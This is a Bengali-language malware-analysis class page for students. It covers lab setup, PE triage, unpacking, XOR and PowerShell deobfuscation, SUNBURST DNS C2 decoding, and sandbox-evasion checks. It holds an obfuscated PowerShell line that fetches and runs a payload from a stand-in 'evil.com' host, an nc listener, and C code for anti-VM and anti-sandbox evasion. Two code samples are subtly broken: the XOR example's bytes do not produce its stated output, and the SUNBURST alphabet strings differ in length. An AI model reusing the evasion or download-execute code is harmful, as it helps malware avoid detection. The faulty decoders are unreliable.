# ক্লাস ০৮: Advanced Malware Analysis — Unpacking ও Deobfuscation 🦠

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঞান:** Assembly, IDA Pro, Windows Internals

---

## 🎯 এই ক্লাসে যা শিখবেন

- Malware analysis methodology (static + dynamic)
- Packer/Protector bypass — unpacking
- Obfuscation techniques ও bypass
- Network traffic analysis (C2 protocol decode)
- Sandbox evasion detection
- Real APT malware sample analysis

---

## ১. Malware Analysis Environment

```
NEVER analyze malware on your real machine!

Setup:
├── VMware/VirtualBox (snapshot নিন!)
├── FlareVM — Windows malware analysis distro
│   (github.com/mandiant/flare-vm)
├── REMnux — Linux malware analysis distro
│   (remnux.org)
└── Isolated network (no internet বা INetSim)

FlareVM ইনস্টল:
1. Windows 10 VM তৈরি করুন
2. PowerShell (Admin):
   Set-ExecutionPolicy Unrestricted
   iex (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/mandiant/flare-vm/main/install.ps1')
3. Snapshot নিন: "Clean State"
```

---

## ২. Static Analysis Workflow

```bash
# ─── Step 1: Initial Triage ────────────────────────────────

# File type ও hash:
file malware.exe
md5sum malware.exe
sha256sum malware.exe

# VirusTotal API (অথবা website):
curl -X POST https://www.virustotal.com/api/v3/files \
  -H "x-apikey: YOUR_KEY" -F "file=@malware.exe"

# ─── Step 2: Strings Analysis ─────────────────────────────
strings malware.exe | grep -E "(http|https|cmd|powershell|reg)"
strings -el malware.exe  # Unicode strings
floss malware.exe    # FLOSS: encoded strings detect করুন

# ─── Step 3: PE Structure Analysis ────────────────────────
# PEStudio, pestool, pefile
pip3 install pefile
python3 << 'EOF'
import pefile
pe = pefile.PE("malware.exe")

print("=== Imports ===")
for entry in pe.DIRECTORY_ENTRY_IMPORT:
    print(f"  {entry.dll.decode()}")
    for imp in entry.imports:
        print(f"    {imp.name.decode() if imp.name else hex(imp.ordinal)}")

print("\n=== Sections ===")
for s in pe.sections:
    print(f"  {s.Name.decode().strip()} entropy={s.get_entropy():.2f}")
    # Entropy > 7.0 → packed/encrypted!
EOF

# ─── Step 4: Import Red Flags ─────────────────────────────
Suspicious imports:
├── VirtualAlloc + WriteProcessMemory + CreateRemoteThread → Injection
├── LoadLibrary + GetProcAddress → Dynamic resolution
├── CryptEncrypt/CryptDecrypt → Ransomware
├── RegSetValue + CreateService → Persistence
├── InternetOpen + HttpSendRequest → C2 communication
└── IsDebuggerPresent + GetTickCount → Anti-analysis
```

---

## ৩. Dynamic Analysis Workflow

```bash
# ─── Step 1: Monitoring Tools চালু করুন ──────────────────
# Process Monitor > Filter: Process Name → malware.exe
# Wireshark: এর আগেই start করুন (network capture)
# Regshot: Registry snapshot নিন (Before)
# Autoruns: persistence দেখুন

# ─── Step 2: Sample চালান ─────────────────────────────────
malware.exe

# ─── Step 3: Analysis ────────────────────────────────────
# Process Monitor: কোন file/registry access হলো?
# Wireshark: C2 connection? DNS lookup? HTTP POST?
# Regshot → Take 2nd snapshot → Compare (persistence কী?)
# Autoruns reload করুন → নতুন entries?

# ─── Step 4: Network Traffic Decode ──────────────────────
# Wireshark → Follow TCP Stream
# যদি encrypted: custom key খোঁজুন RE তে
# Fake C2 server: netcat অথবা INetSim
nc -lvp 443   # listener

# ─── Automated Sandbox Tools ──────────────────────────────
# Cuckoo Sandbox (self-hosted): github.com/cuckoosandbox/cuckoo
# ANY.RUN (online, interactive): any.run
# Hybrid Analysis: hybrid-analysis.com
```

---

## ৪. Packer Bypass — Unpacking

```bash
# Packer = original code কে encrypt/compress করে
# Runtime এ decrypt হয় memory তে
# Entropy > 7.0 দেখলে সন্দেহ করুন!

# Common packers: UPX, MPRESS, Themida, VMProtect, Enigma

# ─── UPX Unpack (সহজ) ──────────────────────────────────
upx -d packed.exe -o unpacked.exe

# ─── Manual Unpacking in OllyDbg/x64dbg ────────────────
# পদ্ধতি (OEP — Original Entry Point খুঁজুন):
# 1. Debugger তে attach করুন
# 2. Entry Point এ break করুন
# 3. "pushad" দেখলে — unpacking stub শুরু হচ্ছে
# 4. ESP register এ Hardware Breakpoint দিন (memory break on access)
# 5. F9 (continue) → OEP তে break হবে (unpacked code!)
# 6. OllyDumpEx দিয়ে memory dump করুন
# 7. ImpREC দিয়ে imports fix করুন

# ─── Unpacking Automation (x64dbg script) ────────────────
# ScyllaHide plugin → anti-debug bypass
# OllyDumpEx → memory dump
# PE-bear → PE headers fix

# ─── Advanced: VMProtect/Themida ─────────────────────────
# এগুলো VM-based — অনেক কঠিন
# Approach: VM handler identify → code emulate
# Tools: VMPDump, VmpSdk-Devirtualizer, VTIL framework
```

---

## ৫. Obfuscation Bypass

```python
# ─── String Obfuscation Decode ──────────────────────────

# XOR cipher:
def xor_decode(data, key):
    return bytes([b ^ key for b in data])

encoded = bytes([0x48, 0x15, 0x14, 0x64, 0x0b, 0x64, 0x08, 0x64])
decoded = xor_decode(encoded, 0x3c)
print(decoded)  # "T41 cmd /c"

# Rolling XOR:
def rolling_xor_decode(data, keys):
    return bytes([b ^ keys[i % len(keys)] for i, b in enumerate(data)])

# Base64 + XOR combination:
import base64
b64_data = "SGVsbG8gSGFja2Vy"
raw = base64.b64decode(b64_data)
final = xor_decode(raw, 0xFF)
```

```python
# ─── PowerShell Deobfuscation ─────────────────────────────
# Malware প্রায়ই obfuscated PowerShell ব্যবহার করে

# উদাহরণ obfuscated:
# Invoke-Expression(&("{1}{0}"-f 'et-Content','-G') ('hxxp://evil.com/payload.ps1'))

# Deobfuscation tool: PSDecode
# github.com/R3MRUM/PSDecode
python3 PSDecode.py obfuscated.ps1

# Manual: powershell এ চালু না করে decode করুন:
$script = 'encoded_script'
[System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String($script))
```

---

## ৬. C2 Protocol Analysis — Real APT Example

```python
# APT29 (Cozy Bear) SUNBURST malware C2 protocol analysis
# DNS-based C2 — domain এর subdomain এ encoded data

# SUNBURST DNS pattern:
# {encoded_victim_id}.{c2_domain}
# avsvmcloud.com → command and control domain

# Decode encoded victim ID:
import base64

def decode_sunburst_b32(b32_str):
    """SUNBURST custom base32 alphabet decode"""
    ALPHA = "ph2eifo3n5utg1j8d94qrsv7yxkwmtczbulp0"
    NORM  = "abcdefghijklmnopqrstuvwxyz234567"
    decoded = b32_str.translate(str.maketrans(ALPHA, NORM))
    return base64.b32decode(decoded.upper())

# Network packet PCAP analysis:
from scapy.all import rdpcap, DNS, DNSQR
packets = rdpcap("sunburst_traffic.pcap")
for pkt in packets:
    if pkt.haslayer(DNS) and pkt[DNS].qr == 0:  # DNS query
        domain = pkt[DNSQR].qname.decode()
        if "avsvmcloud.com" in domain:
            subdomain = domain.split(".")[0]
            print(f"C2 Query: {subdomain}")
            try:
                decoded = decode_sunburst_b32(subdomain[:24])
                print(f"Decoded: {decoded.hex()}")
            except: pass
```

---

## ৭. Sandbox Evasion Detection

```c
// Malware কিভাবে sandbox বুঝতে পারে ও আপনি কিভাবে খুঁজবেন

// Anti-VM checks:
void anti_vm_checks() {
    // 1. CPUID manufacturer string:
    // VMware: "VMwareVMware"
    // VirtualBox: "VBoxVBoxVBox"
    DWORD ecx, edx;
    __asm__ ("cpuid" : "=c"(ecx), "=d"(edx) : "a"(0x40000000));

    // 2. Registry artifacts:
    RegOpenKey(HKEY_LOCAL_MACHINE, "SOFTWARE\\VMware, Inc.\\VMware Tools", &key);

    // 3. Process name:
    // vmtoolsd.exe, vboxservice.exe, wireshark.exe, procmon.exe

    // 4. Hardware artifacts:
    // MAC address starts with: 00:0C:29 (VMware), 08:00:27 (VirtualBox)

    // 5. Timing attacks:
    // RDTSC instruction → very fast in VM (no hyperthreading overhead)
    // SLEEP: sandbox এ sleep অনেক সময় fast-forward হয়
    Sleep(30000);  // sandbox 30s sleep skip করে
    // verify আসলে 30s গেছে?

    // 6. Mouse movement / user interaction check:
    POINT p1, p2;
    GetCursorPos(&p1);
    Sleep(5000);
    GetCursorPos(&p2);
    if (p1.x == p2.x && p1.y == p2.y) exit(0);  // no user!
}
```

---

## ✅ চেকলিস্ট

- [ ] FlareVM + REMnux environment তৈরি করেছি
- [ ] Static analysis (strings, imports, PE structure) করেছি
- [ ] Dynamic analysis (procmon, wireshark) করেছি
- [ ] UPX pack/unpack করেছি
- [ ] XOR obfuscation decode করেছি
- [ ] PowerShell obfuscation deobfuscate করেছি
- [ ] Sandbox evasion technique বুঝি
- [ ] Any.run বা Cuckoo তে sample submit করেছি

---

[⬅️ Class 07: Windows Internals](class-07.md) | [🏠 হোম](README.md) | [➡️ Class 09: C2 Development](class-09.md)
